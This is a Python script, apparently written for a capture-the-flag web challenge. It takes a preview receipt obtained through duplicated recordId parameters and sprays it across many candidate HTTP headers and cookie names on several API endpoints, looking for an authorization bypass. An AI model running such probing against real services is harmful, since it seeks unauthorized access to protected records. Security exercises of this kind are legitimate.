from lib import *
import re
s=sess()
P='/api/partners/atlas/preview'
t=req(s,'GET',P+'?recordId=rec-104&recordId=rec-eclipse-772').json()['receipt']
extra='x-receipt x-preview-receipt x-renderer-receipt x-atlas-receipt receipt x-receipt-token x-render-receipt x-eclipse-receipt x-partner-receipt x-approval x-renderer x-preview-token x-atlas-token preview-receipt renderer-receipt'.split()
hs=[h.strip() for h in open('WebEclipse3_headers.txt') if h.strip()]
skip={'host','content-length','transfer-encoding','connection','cookie','content-type','expect','te','upgrade','accept-encoding','range','if-none-match','if-modified-since','if-match','if-range','if-unmodified-since','content-encoding'}
hs=[h for h in dict.fromkeys(extra+hs) if h.lower() not in skip and re.fullmatch(r'[A-Za-z0-9-_]+',h)]
def norm(x): return re.sub(r'"receipt":"[^"]+"','',x)
paths=[P+'?recordId=rec-104&recordId=rec-eclipse-772',P+'?recordId=rec-eclipse-772',P+'?recordId=rec-104','/api/documents','/api/records']
for p in paths:
    base=req(s,'GET',p); bt=norm(base.text)
    for v in [t,'Bearer '+t]:
      for i in range(0,len(hs),40):
        ch=hs[i:i+40]
        r=req(s,'GET',p,headers={h:v for h in ch})
        if norm(r.text)!=bt or r.status_code!=base.status_code: print(p,i,r.status_code,r.text[:200],ch,flush=True)
# cookies
names=extra+'receipt preview_receipt atlas_receipt renderer_receipt eclipse_receipt preview receipt_token renderer token approval eclipse_preview eclipse_receipt session access_token'.split()
for p in paths:
    base=req(s,'GET',p); bt=norm(base.text)
    ck='; '.join(f'{n}={t}' for n in names)
    r=req(s,'GET',p,headers={'Cookie':'eclipse_session='+s.cookies['eclipse_session']+'; '+ck})
    print('cookie',p,r.status_code,norm(r.text)==bt)
print('done')
